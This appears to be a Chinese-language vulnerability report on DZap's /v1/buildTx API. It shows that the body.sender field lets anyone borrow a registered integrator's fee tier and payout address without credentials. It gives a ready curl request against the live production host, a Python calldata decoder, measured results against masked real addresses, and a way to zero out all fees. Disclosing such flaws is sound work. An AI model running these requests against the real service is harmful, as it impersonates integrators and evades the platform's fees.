# DZap /v1/buildTx：integrator 身份由 body.sender 反查决定，压过 api key

## 原理
`POST /v1/buildTx` 在构造 feeData 前先确定「这单属于哪个 integrator」，优先级：

1. `body.sender` → `integratorsConfig.byAddress[sender.toLowerCase()]`，命中即用；
2. 其次才看请求头 `x-api-key` 归属的 integratorId；
3. 都没有 → 默认平台自身（只收 dzap 协议费）。

源码位置（离线佐证，未发包）：
- `src/common/requestFormatters/integrators/index.ts: getIntegratorIdFromRequest`
  —— 先 `getIntegratorByAddress(sender)`，命中即 `return`，之后才轮到 `apiKeyConfig.integratorId`
- `src/app/integrator/store/integratorsConfig.ts` —— `byAddress` 用 `info.address.toLowerCase()` 建索引，只写首见（`if(!nextByAddress.has(key))`）
- `src/fee/utils/index.ts: getIntegratorFeeSplit` —— 用该 integrator 的 `bps` 与 `protocolSharePercent` 算 `integratorFeeAmount`
- `FeeManager.getFeeConfigForContract` —— feeData 的 integrator 字段 = 该 integrator 的 `swapBridge.address`
  ⇒ **收款方同样由 sender 决定**

后果：任何人不需要注册、不需要 api key，只要把 `sender` 填成某个已注册 integrator 的
`services.swapBridge.address`，就能让平台用这个 integrator 的费率档与收款地址组 feeData，
并让 KMS 对它签 65 字节 fee 签名。

## 前置条件
- 无需账号 / api key / 签名 / 注册（`x-api-key` 对 `/v1/buildTx` 非必需）
- 需要知道**任一已注册 integrator 的 `services.swapBridge.address`**（可从公开枚举面 / admin 面获得）
- **必须直连**：`curl --noproxy '*'` 或 urllib `ProxyHandler({})`；走代理 TLS 失败/被边缘改写 = 假阴性
- 限流 5 req/60s（多档对照需间隔 ≥13s）
- **只读**：不广播、不签名交易

## 第 1 步：单发主判据（拿到带 65B fee 签名的 calldata）

```bash
curl -sS --noproxy '*' -X POST 'https://api.dzap.io/v1/buildTx' \
  -H 'Content-Type: application/json' \
  -d '{
    "fromChain": 8453,
    "sender": "<目标 integrator 的 swapBridge.address>",
    "refundee": "<自控地址>",
    "gasless": false,
    "private": false,
    "hasPermit2ApprovalForAllTokens": true,
    "data": [{
      "srcToken": "0x4200000000000000000000000000000000000006",
      "destToken": "0x833589fCD6eDb6E08f4c7C32D4f71b54bdA02913",
      "amount": "1000000000000000000",
      "srcDecimals": 18, "destDecimals": 6,
      "toChain": 8453, "protocol": "uniswap",
      "recipient": "<自控地址>", "slippage": 1
    }]
  }' -o bt.json -w '%{http_code} %{size_download}\n'
```

期望 `417`（sender 无 allowance 时），`error.debuggingData.callData` 内含完整 calldata（selector `0x50d52584`）、
224B feeData 与 65B feeSig。响应体大小随 sender 档位不同（观察值 6695B / 8231B），属正常。

> 若把 `sender` 换成有余额有授权的地址，可能直接 200 成功——判据届时看 `data`/`quotes.fees` 字段而非 callData。

## 第 2 步：离线解码 feeData（判身份归属与费率）

```python
import json
from eth_abi import decode

cd = json.load(open('bt.json'))['error']['debuggingData']['callData']
args = decode(
    ["bytes32", "bytes", "bytes", "uint256",
     "(address,uint256,bytes)",
     "(address,address,address,uint256,uint256)",
     "(string,address,address,bytes,bool)"],
    bytes.fromhex(cd[2:])[4:])
(integ, fees), = decode(["(address,(address,uint256,uint256)[])"], args[1])
print('integrator       =', integ)
for f in fees:
    print('fee item         =', f)
```

## 第 3 步：判据（三条同时成立才算命中）

1. 解码出的 `integrator` == 你填的 `sender`（大小写无关）；
2. `integratorFeeAmount == floor(amount × bps / 10000 × (1 - share))`；
3. `protocolFeeAmount  == floor(amount × bps / 10000 × share)`。

实测 4 档对照（amount = 1e18，均为 417 响应，逐位吻合）：

| sender 身份（掩码） | 档位 | integratorFeeAmount | protocolFeeAmount | fromAmount |
|---|---|---|---|---|
| `0x9c87…0AD9` | 160bps, share 30 | `11200000000000000` | `4800000000000000` | `984000000000000000` |
| `0xb396…546a` | 30bps, share 30 | `2100000000000000` | `900000000000000` | `997000000000000000` |
| `0xF65e…8653` | 自身已回置 bps=0 | `0` | `0` | `1000000000000000000` |
| `0x5a17…2D3e`（随机未注册，阴性对照） | 回退默认平台 | `0` | `255494407227425` | `999744505592772575` |
| `0xaebe…f7DB`（bps=0, share=0） | 零费率 | `0` | `0` | `1000000000000000000` |
| `0x9c87…0AD9` + 平台自身 `x-api-key` | 160bps | `11200000000000000`（sender 胜出） | `4800000000000000` | `984000000000000000` |

补充判据：`txId` 前缀 = sender 地址片段（如 `0x9c87-a40AD9-…`），证明服务端**以 sender 反查结果**组 feeData 并送 KMS 签名。

## 第 4 步：阴性对照（必做）
把 `sender` 换成随机未注册地址 → 解码出的 integrator 变成默认平台地址、`integratorFeeAmount=0`、只收 `protocolFeeAmount`。
这一步排除了「任意请求都这样」的解释，证明各档差异确实来自 `sender → byAddress` 映射。

## 失败 / 假阴性排查
- **200 而不是 417**：`gasless` 传了 true，或 sender 已有足够 allowance → 换无授权地址
- **400**：`data[]` 缺字段（amount / srcDecimals / destDecimals / toChain / protocol / slippage 都必填）
- **429**：5 req/60s 分桶，退避 60s，不要并发
- **解码出的 integrator ≠ sender**：该地址不属于任何 integrator（索引用 `toLowerCase`，仍不命中即回退默认）
- **fee 全 0 但 integrator 是默认平台地址**：打到了不含该 integrator 的实例（`api.` 与 `zap.` 是两套实现，参数名不同：`fromChain/data[]/gasless` vs `srcChainId/estimateGas`）
- **TLS EOF / 空响应**：走了代理，改 `--noproxy '*'`
- **callData 为空**：不同 `protocol` 分支的构造器可能不同，换主流路由重试

## 影响与边界（不夸大）
- 可证：**身份冒用**（零凭据继承任意 integrator 的费率档与收款地址）+ **费率归零**（借 bps=0/share=0 的 integrator 使 integrator 费与平台协议费同时为 0，`fromAmount` 为全额，等于免费使用平台聚合）+ **优先级缺陷**（sender 压过 api key 归属，持他人 key 也压不住，不持任何 key 也能借用）。
- 未证：不代表能盗取他人资金；本次零广播、零签名、零写库，未触碰任何第三方 integrator 的资金。
- 该缺陷在源码层与实测回显两侧同时坐实，定级 high。